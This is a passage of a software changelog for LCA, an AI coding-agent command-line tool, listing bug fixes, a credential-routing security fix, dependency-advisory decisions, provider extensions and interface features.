    list; LCA's did not, which made a 40-row sectioned list a scroll hunt. The
    query matches the key, the label, and the description, case-insensitively;
    `Esc` clears it before closing; an empty result says `No matching settings`;
    and the cursor indexes the filtered set, so a filter can never leave `Enter`
    pointed at a row that is not on screen.
  - **The class fix:** a drift guard pins the five mirrors against each other
    (`Config` fields, `resolved()`, `KNOWN_KEYS`, `TABLE_KEYS`, and the
    `docs/configuration.md` key table), so the next key added to one and
    forgotten in another fails a test instead of shipping. It was measured
    biting: dropping a `resolved()` row, dropping a `KNOWN_KEYS` entry, and
    removing a doc row each turn a named row red.

- **Three defects in the OpenAI-family wire kit (gh #337, #338, #359).**
  All in `crates/lca-wire-openai`, the SSE and request/usage seam shared by
  every OpenAI-shaped provider.
  - **gh #337:** both streaming decoders did
    `buffer.push_str(&String::from_utf8_lossy(chunk))` **per network chunk**.
    HTTP byte streams do not align with character boundaries, so a
    multi-byte codepoint straddling two chunks became `U+FFFD U+FFFD`:
    an emoji, an accented letter, or CJK text corrupted whenever a packet
    boundary landed mid-character — a matter of timing, not input. Frames
    now split at the byte level and only a *complete* frame is decoded, so a
    split codepoint waits harmlessly in the buffer. Both decoders share one
    framer, which is what stops the twins drifting again.
  - **gh #338 (images):** `build_responses_body` filtered user content for
    `Text` only, so an attached image was discarded — and an image-only
    message joined to an empty string and vanished, meaning the model
    received nothing at all. Images now serialize into the input message's
    content array as `input_image` parts with the bytes inlined as data
    URLs (pi's shape, `detail: "auto"`).
  - **gh #338 (cache accounting):** `responses_usage` hardcoded
    `cache_read: 0` instead of reading
    `usage.input_tokens_details.cached_tokens`, so every prompt-cache hit on
    codex and grok was counted as fresh input and the footer and `/usage`
    overstated spend. It now maps the field and reports `input` as the
    uncached remainder, matching the Chat Completions mapper.
  - **gh #359:** the Responses driver dropped its trailing buffer at EOF
    (a final frame that lost its `\n\n` terminator was discarded) and
    stayed silent on a 200 body carrying no frames (an empty assistant
    message, indistinguishable from a model that said nothing). EOF now
    parses the tail — a `data:` line means a frame that lost its
    terminator, anything else surfaces as a transport error — and a body
    with no frames is an explicit non-retryable transport failure. The
    Chat Completions twin had the same gaps; it gets the same rule.

- **An extension's own fetch to an ungranted host could not ask for
  consent (gh #302, 0.6.x half).** Two defects stacked. `webfetch` ships
  `[capabilities.net] hosts = []` on purpose — every host arrives by
  consent or an ad hoc grant — but the capability layer required a
  *non-empty* host list to consider `net` declared, so the first fetch died
  with `no network capability declared` on the declaration gate, before the
  pattern check a prompt could have helped. And the deny below it was
  terminal: the ad hoc-grant modal and store lived in the tool/permission
  layer and were never consulted for an extension's host-mediated fetch, so
  every URL failed without `--allow-host` (which worked only because it
  plants a grant before the check). Declaration is now the gate
  (`net_declared`, so "declared, no hosts yet" stays distinct from "never
  declared"), and a user-initiated fetch asks where the deny happens —
  allow once, allow always (persisted per project, silent afterwards), or
  deny — through the same modal, store, deny-rule precedence and yolo answer
  every other approval uses. The ask belongs to the call: a provider's
  background endpoint probe still never prompts. Headless is unchanged, and
  a manifest with no `net` table still gets the flat refusal and is never
  offered consent. The WIT `net` import for tool-world guests — without
  which the WASM half cannot fetch at all — rides the 0.7 train
  (#123/#149/#354/#284/#352/#353) and is not in this change; the WASM half
  still reports the deferral plainly.

- **Every turn's cost was counted twice in the footer (gh #327).** Two
  accumulation points existed for the same money: the stream's
  `TurnEvent::Usage` handler grew `chat.usage.*` (including `cost`) as
  events arrived, and `TurnState::reap` added `outcome.usage.cost` again at
  completion — so the footer, `/session` and `/usage` reported double the
  real spend. The stream-side `+=` had a second defect under gh #276's
  partial-usage model: a provider refining its totals across two events
  double-counted even with `reap` removed. Stream events now drive only
  display (the footer's prompt size, the tok/s meter, a turn-local view
  that `absorb`s a refinement and sums a new tool step); the session totals
  fold core's authoritative per-turn usage **once** through one
  `Chat::fold_turn_usage`, which the record-replay path shares so a resumed
  session still reports its history.

### Security
- **Login option routing ignored the provider, storing a key in another
  provider's credential namespace (gh #265).** `LoginFlow::pick` matched
  options by `id` alone across *all* providers and then overwrote the
  requested provider with the matched row's owner. Several providers
  declare `id: "api-key"` / `id: "oauth"`, so choosing "api-key" under
  OpenRouter stored the key in Anthropic's namespace — and that provider
  then gets *sent* the key. A cross-vendor credential leak, not a
  mislabelled row. Matching is now scoped to the named provider, with the
  id-only fallback kept only for the bare `/login` pick (whose rows carry
  their own provider). A miss under a named provider is a named refusal
  rather than a silent reroute.

### Fixed
- **Project memory never froze an *empty* snapshot, so a mid-session
  `learn` mutated `messages[0]` (gh #296).** The pin was
  `Mutex<Option<String>>`, which conflates "not yet initialised" with
  "initialised but empty": a session starting with no `MEMORY.md` stored
  `None`, so a `learn` mid-session (which writes the file) made the next
  transform **re-read** and inject a block into the root system prompt on
  turn 2+ — the same KV-cache bust class gh #299 had just fixed, from a
  different producer. The pin is now tri-state
  (`Mutex<Option<Option<String>>>`: outer = frozen, inner = the snapshot),
  so empty freezes as an initialised `None` and no later `learn` can
  reopen it. Second defect in the same function, also fixed: the read was
  `MemoryScope::Project` only, so facts learned with `scope: "global"`
  were never injected at all — global and project memory are now read
  together into the one snapshot block (ADR-0017, FR-CACHE-5).
- **Skill injection and instruction deltas mutated the vendor's root
  system prompt (gh #299, and the same class in gh #217's path).** Both
  appended their text as a `MessageRole::System` message. Every provider
  builder joins all `System` messages into the vendor's top-level
  `system` / `systemInstruction`, so a *trailing* system message is not
  trailing at all: it is hoisted into the ROOT prompt. The root grew on
  every turn a skill matched and shrank again on the next turn that
  matched nothing — two full KV-cache busts per match/unmatch cycle, and
  the cache-boundary narrowing never fired because the leading messages
  were untouched. Both now send a `User`-role message carrying a
  `[skill instructions]` / `[instructions changed]` wrapper, which stays
  in the conversational stream where it belongs; `messages[0]` and the
  hoisted root string stay byte-identical across match and unmatch turns
  (ADR-0017, FR-CACHE-5/6).
- **A JSON-RPC notification desynchronized the stdio MCP transport
  (gh #291).** `round_trip` and `Session::resource_templates` each read
  exactly one line after sending a request, so a server notification
  (`method` with no `id` — `notifications/message`,
  `notifications/progress`, `notifications/tools/list_changed`, all
  ordinary MCP traffic) was parsed as the reply: "answered without a
  result" from one reader, "answered another call" from the other. The
  real reply then stayed queued, so **every later call on that connection
  read a stale line** — a permanent desync that broke every call after the
  first notification. The selection rules now live once in
  `lca_wire_mcp::response_for` (notifications discarded, our `id` answered,
  a foreign `id` failing loudly and named, bad JSON still a hard error) and
  both readers use it. `Reply` keeps a JSON-RPC error for our id distinct
  from a transport failure, so an unimplemented `resources/templates/list`
  still reads as "no templates" while a desynchronized stream can no
  longer masquerade as an empty listing.

### Changed
- **The reasoning-signature extras bridge is recorded in-tree and pinned
  (gh #289).** The 0.6 `content-block` variant has no `reasoning` case, so
  a thinking run's replay signature crosses the ABI in the message's
  reserved extras map under `thinking-signature`, and the guest rebuilds
  the `Reasoning` block from it. That workaround is live-verified
  (`gemini-3.8-flash` tool turns complete, follow-ups answer) and is now
  the signature transport for the whole 0.6 line, documented in
  `docs/abi-versioning.md` (the 0.6-compat window) and
  `docs/providers/antigravity.md`. The host end — writing the key
  alongside, forwarding `message.extras` verbatim, never overwriting a
  caller's own key — is pinned by `lca-ext-host`'s `reasoning_bridge_tests`;
  the guest end by the antigravity extension's rows. The typed `reasoning`
  WIT case stays 0.7 work (#352, on the #123/#149/#354/#284/#302/#353
  train) and no `wit/` file changed here.

### Fixed
- **A cancellation test's hang guard fired after CI's own kill (CI
  `39044027340`).** `a_fresh_turn_starts_clean_after_cancellation` guards
  its two turns with `tokio::time::timeout` so a hang names itself instead
  of taking the pipeline down. The guards sat at 30 s, but nextest
  terminates a test after 120 s (`.config/nextest.toml`), and on a hosted
  runner the whole test exceeded 60 s of *load* while its second turn's
  own work stayed in the tens of milliseconds — so the guard fired after
  the job was already dead, printing nothing and letting the anonymous
  `TIMEOUT` store the failure (and the panic could not bring the process
  down either: the spinning guest's thread is never joined). Both guards
  now sit at 110 s, just under the terminate, which buys the elapsed
  breakdown and a named failure. No assertion was touched; the test's real
  elapsed-time claim (turn one stopping within 3 s of the cancel) is
  unchanged. See `docs/platform-notes.md` for the load-scale evidence and
  for why the #276 usage merge cannot be the cause.
- **Partial usage reports overwrote instead of merging (gh #276).** A
  provider may report its counters across several stream events —
  Anthropic's `message_start` carries input/cache with output 0, its
  `message_delta` carries output with the prompt counters absent. Every
  accumulator did a whole-struct assignment, so the delta's zeros wiped
  the prompt metrics. The consequence was not cosmetic: prompt tokens read
  0, so `maybe_compact`'s threshold could never fire and a long Anthropic
  session grew until the provider rejected it (FR-SESS-4), while every
  `Record::Assistant` persisted zeros and the footer/`/session`/`/usage`
  under-reported. `Usage::absorb` now merges per field (a later non-zero
  value wins, zero never erases) and the cost block transfers wholesale
  when a later event prices it; the four accumulator sites use it. A
  single-report provider (the OpenAI shape) absorbs to exactly itself, so
  its records are unchanged.
- **Anthropic cache breakpoints grew with history (gh #334).** The
  Messages body planted a `cache_control` breakpoint on the last block of
  **every user message**, so a session with three user turns emitted five
  (system + tools + three messages). Anthropic caps a request at four and
  rejects the rest with `invalid_request_error: At most 4 cache_control
  breakpoints may be specified`. The same arm matched only the user role,
  so a request ending in a tool result got **no** final breakpoint at all
  — the cache tail was silently missing exactly on tool rounds. There are
  now three fixed anchors and never more: the system prompt, the last tool
  declaration, and one post-loop breakpoint on the final block of the last
  serialized message (which covers a tool-result final, since that
  serializes as `role: user`).
- **Anthropic assistant `thinking` blocks serialized after text
  (gh #335).** `content_blocks` merged the text segments and pushed them
  at index 0, then appended the reasoning blocks. Anthropic requires
  `thinking`/`redacted_thinking` to precede every other assistant content
  block, so replaying a thinking turn failed with
  `thinking blocks must precede all other content blocks` — turn 2 of any
  thinking conversation. Reasoning now serializes first (relative order
  preserved, signatures verbatim), then the merged text, then `tool_use`.
- **`[limits] memory_mb` was parsed as bytes, and `[limits]` was ignored
  without `[capabilities]` (gh #287).** Two defects in the manifest's
  resource-hint table. `memory_bytes` was assigned the raw `memory_mb`
  number, so a manifest asking for 64 MiB got a **64-byte** limiter —
  Wasmtime then traps on the guest's first 64 KiB page with `memory
  minimum size of 17 pages exceeds memory limits`, and the extension never
  runs at all. The clamp order was wrong twice over as well:
  `.min(MAX_MEMORY_BYTES)` ran on the un-multiplied value, so a 1000-MiB
  ask clamped to 1000 *bytes*. `memory_bytes` is now
  `memory_mb.saturating_mul(1 MiB).min(MAX_MEMORY_BYTES)` — multiply
  first, clamp the bytes after. Separately, the parse call sat inside the
  `[capabilities]` branch, so a `[limits]`-declaring extension with no
  capabilities table silently ran on the host's defaults; it is parsed
  unconditionally now (`Ok(None)` when the table is absent). The schema's
  `memory_mb` description never stated the unit, which is how the drift
  survived — it now says mebibytes. No shipped extension declares
  `[limits]`, so no released manifest was affected; the trap was reachable
  by any third-party manifest that did.
- **A `tools` capability blocked every install (gh #307).** The
  install-time consent generator enumerated the capability vocabulary
  with a nine-arm match and a wildcard error arm. The `tools` capability
  (ABI 0.6, gh #77) had landed in the WIT, the host's manifest parser,
  and `docs/capabilities.md`, but never got its consent arm — so
  installing ANY extension declaring `[capabilities.tools]` failed
  immediately with `invalid artifact: unknown capability 'tools' in the
  manifest`, before a consent screen could appear. The arm is added with
  the documented sentence ("This lets it list, activate, and call other
  tools in the session."), and the root-cause class — vocabulary drift
  between mirrors — gets a guard: a test reads the capability names from
  `schemas/extension-manifest.schema.json` (the normative manifest source)
  and asserts `consent_lines` handles every one, so the next capability
  added to the schema without an arm fails at the vocabulary's growth
  point. The reverse direction is now gated too:
  `scripts/docs-consistency.sh` fails when a schema capability has no
  `### <name>` section in `docs/capabilities.md`, and the `tools`
  section's quoted consent sentence was corrected to match the code.
- **`session gc` deleted live tool-result images (gh #311).** The mark
  set was built by a walker that matched `user` attachments and a
  `tool-result`'s oversized-text `attachment`, but never
  `ToolResult.images` — the field gh #113 added for images a tool
  returned. A result carrying only images has `attachment: None`, so the
  pattern did not match at all and `lca session gc` **permanently deleted
  live images**, after which turn assembly and export failed on the
  missing files. Silent, destructive, on a documented user command.
  The root cause was drift: the export walker had learned about `images`
  in #113 and the gc walker had not, so there are now **three** callers
  of one shared walker,
  `lca_session::attachments::referenced_attachments` — gc's mark set, the
  export's attachment map, and the export's inlined-image set — with a
  checklist naming each hash-bearing record field and each deliberately
  excluded one. `ToolResult.full_output_path` is excluded because it is a
  path derived from `attachment`, not an independent hash. Verified: a
  tool-result image survives gc, a text spill survives, a user attachment
  survives, a genuinely unreferenced file is still swept (gc is not
  neutered), and export lists exactly the same hash set before and after.
- **Truncated WebP headers panicked the image widget (gh #358).** The
  dimension sniffer proved 16 bytes of `RIFF….WEBP` magic and then read
  the canvas size with direct indexing: `VP8X` and `VP8 ` reached byte 29,
  `VP8L` byte 24. Any 16–29-byte file carrying the magic — a truncated
  download, a corrupt attachment, a text file renamed `.webp` — aborted
  the process with `index out of bounds` inside `image_dimensions`, which
  runs on **every** transcript render and resize (a panic there is fatal
  in the release profile, not recoverable). All three arms now read
  through checked slices, so a short header reports no dimensions and the
  renderer draws its placeholder. Sibling audit: the PNG and GIF arms were
  already safe, and the JPEG segment walker is **provably** bounded — its
  `while i + 9 < bytes.len()` guard means the largest index the body
  touches (`i + 8`) satisfies `i + 8 <= len - 2`, so no input escapes
  (verified over ~303k probes and 8.3M loop-body entries, margin ≥ 1);
  it was left unchanged. Guards: the full 0..=30 truncation matrix per
  chunk kind, positive dimension rows per chunk kind, two `proptest`
  properties (no byte buffer panics, no magic-prefixed buffer panics), and
  a real-terminal row attaching a truncated `.webp`.
- **`@file` truncation panicked on multi-byte UTF-8 (gh #263).**
  `expand_at_files` capped inlined files with a plain
  `String::truncate(INPUT_MAX_BYTES)`, which panics when the 1 MiB index
  lands inside a multi-byte character. A CJK-, emoji-, or
  accent-heavy file of just over 1 MiB therefore crashed the CLI with
  `byte index 1048576 is not a char boundary` before any model call
  (exit 101 — a panic in a production path). The cut now lands on the
  nearest character boundary at or below the bound via
  `str::floor_char_boundary` (stable on the pinned 1.98.1, no new
  dependency), so the straddling character is dropped whole and the
  truncation marker still appends. Same-class sibling audit: the piped
  stdin cap truncates a `Vec<u8>` (cannot panic),
  `lca-ui/src/render.rs` truncates a `Vec<String>` (cannot panic),
  `lca-tools`' `read_up_to` truncates a byte buffer, the TUI editor's
  cuts come from `char_indices`, the markdown fence trim subtracts a
  `trim_start` byte length, and antigravity's family trim subtracts an
  ASCII suffix length — all provably on char boundaries, none changed.
- **Dependency audit: three `zip` extraction advisories, manager-approved
  ignore (gh #349 follow-on).** A fresh advisory-database pull (2026-10-09/10)
  now flags `zip`'s extraction path: RUSTSEC-2026-0367 (SUID/SGID bits
  preserved on extract), 0368 (`ZipArchive::extract` symlinks escaping the
  destination), and 0369 (Unix permissions applied through those
  symlinks). All three fire only through `ZipStreamReader::extract()` /
  `ZipArchive::extract()`, which LCA never calls — `read_archive` does
  per-entry reads behind its own `valid_archive_path` traversal guard, and
  the writes use `ZipWriter`. Patch is `zip >= 9.0.0` with no 2.x
  backport; bumping to 9 warps in `nix`/`typed-path`/`zopfli` for an
  unreachable code path, so the three IDs join `deny.toml`'s ignore list
  with the dead-code evidence. The `zip` 2.x line is also being
  yanked/un-yanked upstream (the index toggled repeatedly on
  2026-10-16/17), so `zip` carries a cargo-deny yank-ignore in the same
  array, making the yank check deterministic without moving the pin. No
  behavior change; the `version = "2"` manifest line is unchanged.
- **Antigravity model listing on real payloads (gh #236).** The
claimed 10M-fuel exhaustion did not reproduce on the fresh
component (measured floor: ~1.5M for a 12 KiB / 32-model catalog,
~6M for 49 KiB / 128 models); the production budget moves to a
measured 25M anyway for catalog-growth headroom, shared as one
const across both host sites and the manifest default. A trapped
listing now warns loudly with the extension named instead of
dissolving into `offers no models`, and provider switching falls
back to the new provider's first model when neither the current
nor the default id matches. Guards: a realistic-catalog listing
through the shipped component, a half-budget margin probe at 4x
catalog size, and the refreshed component fixture.
- **Overlay SGR hygiene (gh #238).** One `splice_segment` seam
now serves the jump indicator, side panel, tooltip, and drawer
glyph: each layer opens and closes its own SGR state, so
transcript italics and background bands neither tint overlays nor
leak past them (the right slice re-arms the base state as FR-UI-23
established).
- **C-c clears the composer (gh #225).** The first C-c with text
present clears it (standing down an armed exit); empty-armed C-c
exits on the second tap, as the hint always promised.
- **Hover no longer scrolls pickers (gh #230).** The rolling window
holds while the selection sits inside it, so hover highlights in
place; wheel and keys rescroll by leaving it.
- **Drawer tab pinned, panel tinted (gh #237).** The drawer tab
sits on the transcript window's bottom row (left of the scrollbar
closed, panel edge open) with a `│` border and `sidePanel` tint
covering the transcript behind it.
- **Friendly settings labels (gh #235).** The selector paints human
labels with the highlighted row's help in the pinned hint, sections
breathe, and `ui.tree_filter_mode` joins the inventory.
- **Session migration (gh #98).** `lca migrate <id>`
backfills linkage on pre-linkage logs with backup and lossless
verification (views identical or refused); already-current logs
report and write nothing; mismatches and truncated logs refuse
with what to fix. Unknown-future lines ride through verbatim.
- **Session tabs (gh #209).** Ctrl+T opens a tab, Ctrl+W closes
(empty composer; with text it still deletes a word), Ctrl+Tab cycles,
Alt+1-9 jump, click selects/closes/adds. Each tab keeps its session,
composer draft, and scroll; transcripts replay from the log on
switch (scrollback appends a transition divider, fullscreen swaps
in place). Single tab collapses to `[+]`. Ctrl+T belonged to
thinking-expand, which moves to Alt+T. Mid-turn tab moves refuse;
background turns stay a follow-up.
- **Session extras (gh #75).** Resume rows carry bookmark names
and the filter matches them; `/name` aliases `/rename`; `lca delete`
and `/resume` Ctrl+D (with inline confirm, never the live session)
trash recoverably. `--no-session` stays the cheap volatile answer
(true in-memory needs a RAM backend: deferred, not built).
- **Lazy sessions (gh #122).** Fresh sessions leave no directory
until the first record (TUI, headless, and tabs alike); pending
titles, renames, and model choices apply at materialize; reads stay
empty and closes stay silent until then.
- **Custom tree rows (gh #137).** Extension `custom`/`custom-message`
records join the entry tree as their own kinds; assembly already
injects only the live chain, pinned by a guard.
- **DAG tree navigator (gh #231).** `/tree` is a graphical
navigator now: branch connectors (`├─`/`└─`/`│`), role markers,
Up/Down walk, Left/Right fold, `f` filter cycling
(`default`/`no-tools`/`user-only`/`labeled-only`/`all`, opening on
`ui.tree_filter_mode`), Enter branches in place, `e` edits the
bookmark through the host. Tool traffic joins the entry tree as its
own kind (hidden by default).
- **Slash outputs ride the transcript (gh #234).** Informational
multi-line outputs (`/help`, `/hotkeys`, `/changelog`, a bookmark
list) append as scrollable transcript entries pi's way; the dock
stays a 1-2 line anchor for short confirmations and errors.
- **Async catalog discovery (gh #232).** `/model` opens instantly on
the #233 snapshot (or a loading spinner when unlisted) and a
background thread fills the picker in place; an empty discovery
still falls through to endpoint consent (#31). Async refresh runs
only on a cache miss; login/switch/grant/reload/scope events cancel
a pending arrival.
- **Slash dispatch freeze (gh #233).** The model catalog enumerates
lazily on bare `/model` only and snapshots behind it; every other
command dispatches without touching providers. Login, switch,
grant, reload, consent-delivery, and scope events invalidate the
snapshot. Async discovery stays a follow-up (#232).

- **Sessions phase 3 (gh #37, epic complete).** `/tree` browses the
live session's entry tree (oldest-first rows, depth indent, label
marks, live ticks) on the rolling-window picker chrome, and Enter
branches there in place with the chain replayed (session switches
stay on `/resume`, forking on `/fork`). `/rename <name>` trails a
`session-info` entry through the shared rename path (`lca rename`,
`--name`, and clone titling ride it); `/resume` keeps showing the
meta title. No migration is built (note below).
- **Sessions phase 2 (gh #37).** In-file branching on top of forks
(ADR-0046): every record carries an additive optional `parent`
(old lines load parentless under the unknown-fields rule);
`branch-point` jumps continue the same log with no new session
directory; `branch-summary` records the abandoned tip plus lesson
and assembles as context. Display reads, the transcript, and model
context follow the tip ancestry (log-order fallback where links are
absent); audit, gc reachability (minus compacted-away records),
labels, and exports see the whole file. Forking at a branched
record inherits its chain.
- **Sessions phase 1 (gh #37, #80-part).** ADR-0046 keeps fork
directories as the branch container and layers tree semantics on
top: `/label [n] <name>` bookmarks a message, `/labels` lists every
bookmark, `/jump <name>` branches at the mark and switches (all on
record ids; latest label wins, absent clears, export carries them).
Trust flags onto ADR-0039: `-a`/`--approve` trusts the project for
the run, `--no-approve` (`--na`) treats it as untrusted, refusing
each other with exit 2; without flags the stored decision stands,
else `trust.default_project` (`ask`/`always`/`never`, default
`ask`, user file only) is the fallback. Session trust now opens the
project file at load, so `/reload` picks up a mid-session trust
without a restart.
- **MCP bridge phase 3 (gh #53, epic complete).** `mcp.json`
(user + trusted-project, pi merge rules) loads through the session
manager: `/mcp` verbs (status, reconnect, enable/disable with
project overrides, exposure set/cycle, background OAuth login,
logout), resources (`list_mcp_resources`,
`list_mcp_resource_templates`, `read_mcp_resource` at the widest
exposure), per-tool exposure (`toolExposure`) with `tool_search`
discovery, and the `## MCP servers` prompt section. Shell
management waits for #171 (0.7).
- **MCP bridge phase 1 (gh #53).** ADR-0045 decides extension-bridge
over host-service: `extensions/mcp` serves external stdio MCP servers
as a `tool-catalog` suite (pi's `mcp__<server>__<tool>` names,
`direct`, annotations carried). Each spawn passes the permission
prompt; a denial is recorded and the server never starts. A
one-tool echo fixture plus a scripted turn prove it end to end.
OAuth/remote/resources/management stay explicitly out (later
phases).
- **MCP bridge phase 2 (gh #53).** Streamable-HTTP transport over
`net` (JSON/SSE envelopes, session ids, transient retry on reads,
per-request timeouts) plus OAuth (dynamic registration, PKCE
loopback flow, credential-namespace token store, refresh, purge,
step-up scopes). Mock remote + mock IdP journeys prove it end to
end. Still out (phase 3): `mcp.json`, `/mcp` + CLI, resources,
exposure levels, system-prompt section.
- **Mouse keystone + scrollbar drag (gh #164).** SGR-1006 normalizes
  to `MouseEvent` (Down/Up/Move/Wheel + modifiers, 1003 hover) with
  a `MouseRegion` hit-test table (no component tree). The scrollbar
  thumb paints solid on hover and drags map pointer Y to scroll;
  selections never start on the bar, and a drag release never copies.
- **Editor mouse (gh #165).** Clicking the composer places the caret
  (wrap/padding/wide-glyph aware) and focuses even with a picker open
  (the picker takes the Escape path). In-buffer drag-select stays a
  named follow-up (it needs an editor selection model).
- **Picker mouse (gh #167).** Hover highlights, press-and-release
  confirms (the checklist toggles), wheels walk the selection, and
  the backdrop dismisses without submitting. Host dialogs and native
  consent modals keep their keys - the backdrop never answers one.
- **Tabs widget (gh #208).** A horizontal bar / vertical rail
  primitive (plain markers + host spans, keyboard + mouse) for future
  session tabs and panel sections. No product surface yet.
- **Transcript clicks (gh #166).** Thinking clicks cycle snippet →
  full → hidden (Ctrl+T shares the cycle); tool-card headers expand
  that card only (bare running cards ignore the click); the jump
  indicator was already clickable and stays pinned.
- **Drawer tab (gh #207).** A one-cell ◀/▶ handle toggles the
  extension panel: margin when closed (only with a registered panel),
  panel edge when open, accent on hover, hovering names it (see below).
- **Hover tooltips (gh #210).** A stationary pointer names drawer,
  steppers, jump, tool cards (Expand/Collapse follows state), and
  thinking runs: borderless blocks, quadrant-flipped inside the frame,
  250 ms to show, gone on any move, press, wheel, key, or resize.
- **Wheel velocity (gh #206).** Pi's acceleration curve in `auto`
  (one line isolated, toward six on a fast spin) with Alt ×5; numeric
  settings stay fixed.
- **Invocation: `@file`, stdin, `--`, `--offline` (gh #71).**
  `@path` positionals inline text (`<file name>` shape, 1 MiB bound)
  or stage images; piped stdin prepends the first prompt; `--` stops
  parsing; redirected streams mean print mode; `--offline`/`LCA_OFFLINE`
  silences automatic network (model traffic still flows).
- **Tool selection flags (gh #67).** `-t/--tools` (allowlist or
  `+`/`-` deltas, `*` globs), `--exclude-tools`, `--no-builtin-tools`,
  `--no-tools`; unknowns warn; `tool_search` pins with the flags.
  `defaultTools` stays a follow-up.
- **Session flags (gh #69).** `--session-id` (exact or created,
  pi charset), `--no-session` (volatile, grants stay real),
  `--name` (titles fresh, renames opened), `--fork` (tip clone,
  `--session-id` chooses its id); pi exclusivity refused up front.
  `--session-dir` stays a follow-up.
- **Resource flags (gh #70).** `-e` files register per-run (same
  consent; dirs contribute skills), `--skill`/`--theme` load per-run
  (CLI precedence; explicit theme dirs first), `--no-extensions`
  (providers still resolve), `--no-skills`, `--no-themes`; bad paths
  refuse. `--prompt-template` stays a follow-up.
- **Startup header + `ui.quiet_startup` + `/changelog` (gh #131).**
  The transcript head names the version plus the loaded resources
  (context paths that exist, extension/skill/template counts).
  `ui.quiet_startup` (`false` | `true` | `"header"`, pi naming)
  hides in layers. `/changelog` shows the embedded changelog's
  latest released section; the update notice points at it.
- **Double-escape action (gh #132).** Esc Esc with an empty editor
  opens the branch tree or the fork picker per
  `ui.double_escape_action` (`tree` | `fork` | `none`, pi default
  `tree`); `ui.tree_filter_mode` parses but stays inert by
  documentation (LCA's tree lists sessions, nothing to filter).
- **Display settings inventory (gh #82).** Nineteen typed keys in
  LCA naming (`ui.*`, `terminal.*`, `images.*`, `markdown.*`) with
  pi's domains; the thirteen that bite apply live through
  `/settings`, six stay inert by documentation (see the key table
  for which and why).
- **Prompt templates (gh #58).** Markdown files become `/`
  commands: user (`~/.lca/prompts`) + project (`.lca/prompts`)
  dirs, frontmatter description + argument-hint in completion,
  `$1`/`$@`/`${1:-default}`/`${@:N:L}` over shell-like args.
  Invoking fills the editor (never auto-submits).
- **`tool.edit_requires_read` toggle (gh #117).** Off is pi parity
  (blind edits allowed, the default); on keeps LCA's read-before-edit
  staleness guard. Documented as a settled divergence (kept,
  default-off).
- **`/fork` picker + in-process switch (gh #203).** Bare `/fork`
  opens the transcript's user messages (latest selected, pi's
  `UserMessageSelector` shape); choosing forks AND switches in
  place with the text restored into the editor. `/fork <n>` skips
  the picker down the same path.
- **`/scoped-models` checklist (gh #204).** Toggle the `Ctrl+P`
  rotation from a checklist modal (pi's `scoped-models-selector`
  shape): space toggles, `a` flips all, enter persists
  `models.enabled` and updates the live rotation, escape discards.
  A set covering every model persists empty (no restriction); an
  empty set refuses.
- **Categorized `/settings` (gh #174).** Section dividers over the
  full scalar inventory (pi's list is flat), with inline editing
  for free-text and numeric rows (enter applies, escape cancels,
  untouched buffers write nothing).
- **Prompt stepper (gh #173).** Jumps pin the prompt to the
  viewport's top row; the scrollbar gains clickable ▲/▼ steppers;
  `Shift+Up/Down` step like `Alt+Up/Down`; Shift+wheel steps in
  fullscreen (plain wheel still scrolls).
- **Bare `-r` picker + `--session` (gh #110).** `lca -r` opens the
  session picker over a fresh session (pi parity); `--session
  <id|path>` resumes direct, resolving session-directory paths too;
  `-r <id>` keeps working. A picker next to a prompt is a usage
  error, as are the contradictory pairs.
- **Token-derived cost (gh #125).** A curated `pricing.toml` (verified
  entries only) fills a zero reported cost at the turn, so `/session`
  and the footer show running cost for listed models; unlisted models
  stay tokens-only, and a reported cost is never overwritten.
- **`/reload` without restart (gh #130).** Re-runs discovery for
  settings, extensions, prompts, themes, and keybindings (the registry
  swaps under a lock turns never disturb); skills and context were
  already live per turn. Does not reload: the provider/model
  generation, credentials, the shell backend, markdown transformers,
  and applied interface chrome.
- **`shell.command_prefix` (gh #133).** A prefix prepended to every
  shell command (pi's `shellCommandPrefix`), joined with a newline so
  `export`/`source` lines take effect; applies to both transports.
- **Typed `ui.fullscreen` (gh #112).** The key joins the config
  schema (TOML honored, malformed loud); `ui.json` parses typed (an
  unrelated `true` no longer enables) with precedence persisted >
  config > scrollback, and malformed persistence falls back with a
  transcript-head warning.
- **`builtin:` disable syntax (gh #139).** `lca ext disable
  builtin:compaction-default` writes the same per-project flag the
  loader reads for the plain name (pi's spelling); no second record.
- **Thinking budgets, signatures, picker hiding (gh #41).**
  `[thinking.budgets]` tunes per-level token budgets (pi's
  built-ins) onto the Anthropic wire as `thinking.enabled`; the
  assistant record persists `reasoning_signature` +
  `provider_thinking_level` and replay resends signatures verbatim
  (redacted blocks keep theirs); the `/thinking` picker hides
  levels the model does not offer. Deferred responses stay a
  documented deferral (no producer yet).
- **Anthropic inline-tools beta kit (gh #201).** `frozen_tools` +
  `__pi_deferred_placeholder__`, `tool_addition`/`tool_removal`
  system blocks, and the `inline-tools-2026-09-15` beta constant
  land in `lca-wire-anthropic`; the header and turn state ride
  with `extensions/anthropic` (#183).
- **Anthropic provider extension (gh #183).** `extensions/anthropic`:
  Messages on the shared wire kit (cache breakpoints, P5A thinking
  signatures/budgets), API key + Claude Pro/Max OAuth (browser
  loopback + copy-code paste, JSON exchange), a four-model static
  table. The host's callback parser accepts the `code#state` paste.
- **OpenRouter provider extension (gh #185).** `extensions/openrouter`:
  one-click OAuth PKCE provisioning a permanent key, chat completions
  on the shared OpenAI kit, live `/models` discovery with a curated
  floor. `openai-compatible` stays strictly key-only (guarded).
- **GitHub Copilot provider extension (gh #184).** `extensions/github-copilot`:
  device-code flow, Copilot token mint, `proxy-ep` routing, Copilot
  headers, per-account model catalog. The host shows device codes
  beside the page (a `#code=` fragment convention — freeze-safe, no
  new host import) and skips the paste prompt while polling.
- **Meta provider extension (gh #186).** `extensions/meta`: RFC 8628
  device flow splitting identity from the minted day-key (refresh is
  the same mint; 401/403 purges), chat completions, two-model table.
- **Kimi Code provider extension (gh #187).** `extensions/kimi-coding`:
  device flow to the token triple, refresh retrying 429/5xx, chat
  completions, two-model table.
- **llama-server provider extension (gh #62).** `extensions/llama`:
  loopback router over `net-local` (chat completions + catalog with
  load states and windows), one-shot `/llama list|load|unload`
  commands (native delivery; the sandboxed command world has no net
  and declines in text). No curated floor for your own GGUFs.
- **Retry inventory (gh #83).** `provider.retry_base_delay_ms`
  tunes the backoff base (pi's `retry.baseDelayMs`); `retry_limit = 0`
  is pi's `retry.enabled = false`. No transport switch, no max-delay
  cap, no per-request timeout — documented divergences. The proxy
  stays env-only by decision (no `net.proxy_url` key: credentials
  must not land in files).
- **Crash reports + `lca doctor` (gh #81).** The panic hook writes
  `~/.lca/crash-*.log` (version, loaded extensions, message,
  faulting frames; newest ten kept) and `lca doctor` dumps version,
